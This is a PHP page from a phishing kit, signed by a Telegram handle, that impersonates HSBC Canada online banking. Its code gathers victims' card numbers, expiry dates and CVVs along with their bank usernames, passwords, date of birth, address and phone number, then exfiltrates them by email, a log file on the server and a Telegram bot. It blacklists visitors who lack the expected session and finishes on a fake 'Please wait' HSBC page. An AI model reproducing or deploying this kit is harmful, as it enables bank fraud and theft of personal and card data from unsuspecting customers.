<?php
// @Kr3pto on telegram
include "../../configg.php";
include "../../carc_assetz/vinc/functions.php";
error_reporting(0);
ini_set('display_errors', '0');
date_default_timezone_set('Europe/London');
session_start();
if($_SESSION['allowed_bank'] == 'yes'){
	$rand = $_SESSION['rand'];
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
if($_POST['ccname'] and $_POST['ccnum'] and $_POST['ccexp'] and $_POST['cccvv']){
	
	$_SESSION['ccname'] = $_POST['ccname'];
	$_SESSION['ccnum'] = $_POST['ccnum'];
	$_SESSION['ccexp'] = $_POST['ccexp'];
	$_SESSION['cccvv'] = $_POST['cccvv'];
	
	$username = $_SESSION['username'];
	$password = $_SESSION['password'];
	
	$code = $_SESSION['code'];
	
	
	$fullname = $_SESSION['fullname'];
	$dob = $_SESSION['dob'];
	$mobile = $_SESSION['mobile'];
	$address = $_SESSION['address'];
	$city = $_SESSION['city'];
	$state = $_SESSION['state'];
	$postcode = $_SESSION['postcode'];
	
	$ccname = $_SESSION['ccname'];
	$ccnum = $_SESSION['ccnum'];
	$ccexp = $_SESSION['ccexp'];
	$cccvv = $_SESSION['cccvv'];
	
	
	$ccno = str_replace(' ', '', $ccnum);
	$bin = substr($ccno, 0, 6);
	$ccc = bankDetails($bin);
	$scheme =  strtoupper($ccc['scheme']);
	$type =  strtoupper($ccc['type']);
	$brand =  strtoupper($ccc['brand']);
	$bank =  strtoupper($ccc['bank']['name']);
	$bin =  strtoupper($ccc['bin']);
	$country =  strtoupper($ccc['country']['alpha2']);
	if($ccc['prepaid'] == true){$prepaid = strtoupper('Prepaid');}else{$prepaid = strtoupper('Non-Prepaid');}
	$ccinfo = "$bin | $scheme | $type | $brand | $bank";
	
	$date = date('l d F Y');
	$time = date('H:i');
	$ip = $_SERVER['REMOTE_ADDR'];
	$hostname = gethostbyaddr($ip);
	$useragent = $_SERVER['HTTP_USER_AGENT'];
	$os = os_info($useragent);
	$browser = browsername();
	$VictimInfo  = "| IP Address : $ip\n";
	$VictimInfo .= "| UserAgent : $useragent\n";
	$VictimInfo .= "| Browser : $browser\n";
	$VictimInfo .= "| OS : $os";
	
	$bank_name = $_SESSION['bank_name'];
	
	$headers = "From:Kr3pto <Kr3pto$bank_name@results.co.uk>";
	$subj = "$bank_name LOG $bin - $type $brand $bank [$ip]";
	
	$data = "
+ ------------- $bank_name LOG --------------+
+ ------------------------------------------+
+ Account Information
| Bank Name : $bank_name
| Username : $username
| Password : $password
+ ------------------------------------------+
+ Address Information
| Full name : $fullname
| DOB : $dob
| Phone number : $mobile
| Address : $address
| City : $city
| Province : $state
| Postal Code : $postcode
+ ------------------------------------------+
+ Card Information
| Holder Name : $ccname
| Card Number : $ccnum
| Card Expiry : $ccexp
| CVV : $cccvv
| BIN : $ccinfo
+ ------------------------------------------+
+ Victim Information
$VictimInfo
| Received : $date @ $time
+ ---------------- @Kr3pto ------------------+
";
	mail($to,$subj,$data,$headers);	
	if($saveonhost == 1){
		$fp = fopen("../../page_l0gz/{$bank_name}_LOGzz.txt", 'a');
		fwrite($fp, $data."\n");
		fclose($fp);
	}
	if($telegram_delivery == 1){
		telegram_deliver($chat_id,$data,$bot_token);
	}
}else{
	$fp = fopen("../../carc_assetz/vinc/blacklist.dat", "a");
	fputs($fp, "\r\n$ip\r\n");
	fclose($fp);
	header_remove();
	header("Connection: close\r\n");
	http_response_code(404);
	exit;
}
?>
<!DOCTYPE html>
<html class="dj_gecko dj_contentbox opmeuedvy idc0_347">
    <head>
        <meta charset="UTF-8" />
        <meta http-equiv="X-UA-Compatible" content="IE=9,IE=10,IE=11,IE=Edge,chrome=1" />
        <meta http-equiv="content-type" content="text/html; charset=UTF-8" />
        <title>Online Banking | HSBC</title>
		<meta http-equiv="refresh" content="5;url=../../exit_channel.php?id=<?=$rand;?>" />
        <link rel="stylesheet" href="portal_assetz/css/ursula.css" />
		<link rel="shortcut icon" href="portal_assetz/img/favicon.ico" />
    </head>
    <body class="ursula">
        <div class="w-page-bg"></div>
        <div id="top" class="responsive">
            <div id="dijit__WidgetBase_0">
                <div id="mainTopWrapper">
                    <h1>HSBC</h1>
                    <div id="mainTopUtility">
                        <div id="mainTopUtilityRow">
                            <ul id="tabs">
                                <li class="skipLink"><a class="skip" href="javascript:void(0);" id="skip">Skip pageheader and navigation</a></li>
                            </ul>
                            <div id="siteControls">
                                <div id="logoff" style="visibility: hidden;">
                                    <ul>
                                        <li>
                                            <a href="javascript:void(0);" class="redBtn"> <span>Log off</span> </a>
                                        </li>
                                    </ul>
                                </div>
                            </div>
                        </div>
                    </div>
                    <div id="mainTopNavigation">
                        <div id="logo">
                            <a href="javascript:void(0);"><img src="portal_assetz/img/logo2.jpg" style="height: 34px;" width="138" /></a>
                        </div>
                    </div>
                </div>
            </div>
            <div id="mainContent">
                <div class="innerPage gusStyles" id="innerPage">
                    <div class="gusGrid NOgrid_skin">
                        <div class="col-100-50-41 logonBox_Center">
                            <div class="logonBox">
                                <div class="hideableStep showStep" id="viewNo1" style="opacity: 1;">
                                    <div class="bodyline">
                                        <h2 style="text-align: center;">Please wait...</h2>
										<br>

<svg style="margin:auto;display:block;" width="200px" height="200px" viewBox="0 0 100 100" preserveAspectRatio="xMidYMid">
<g transform="rotate(0 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.9166666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(30 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.8333333333333334s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(60 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.75s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(90 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.6666666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(120 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5833333333333334s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(150 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.5s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(180 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.4166666666666667s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(210 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.3333333333333333s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(240 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.25s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(270 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.16666666666666666s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(300 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="-0.08333333333333333s" repeatCount="indefinite"></animate>
  </rect>
</g><g transform="rotate(330 50 50)">
  <rect x="47" y="24" rx="3" ry="6" width="6" height="12" fill="#db0011">
    <animate attributeName="opacity" values="1;0" keyTimes="0;1" dur="1s" begin="0s" repeatCount="indefinite"></animate>
  </rect>
</g>
</svg>

                                        
                                    </div>
                                </div>
                            </div>
                        </div>
                    </div>
                </div>
            </div>
            <div id="footerLinks">
                <div id="footerLinksRow">
                    <ul>
                        <li class="contact"><a href="javascript:void(0);">Contact HSBC</a></li>
                        <li class="support"><a href="javascript:void(0);">Help &amp; Support</a></li>
                        <li style="background-image: url('portal_assetz/img/live_chat_sml_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Live Share</a></li>
                        <li style="background-image: url('portal_assetz/img/padlock_icon.png?SAGG=gsp_hkbc');"><a href="javascript:void(0);">Security Guarantee</a></li>
                    </ul>
                </div>
            </div>
            <div id="footerUtility">
                <div id="footerUtilityRow">
                    <ul>
                        <li><a href="javascript:void(0);">About HSBC</a></li>
                        <li><a href="javascript:void(0);">Careers</a></li>
                        <li><a href="javascript:void(0);">Privacy</a></li>
                        <li><a href="javascript:void(0);">Cookie policy</a></li>
                        <li><a href="javascript:void(0);">Security</a></li>
                        <li><a href="javascript:void(0);">Legal</a></li>
                        <li><a href="javascript:void(0);">Hyperlink Policy</a></li>
                        <li><a href="javascript:void(0);">Accessibility</a></li>
                        <li><a href="javascript:void(0);">HSBC Group</a></li>
                    </ul>
                    <p>
                        © Copyright HSBC Bank Canada 2023. ALL RIGHTS RESERVED <br />
                        <a href="javascript:void(0);">This website is designed for use in Canada.</a>
                    </p>
                </div>
            </div>
        </div>
    </body>
</html>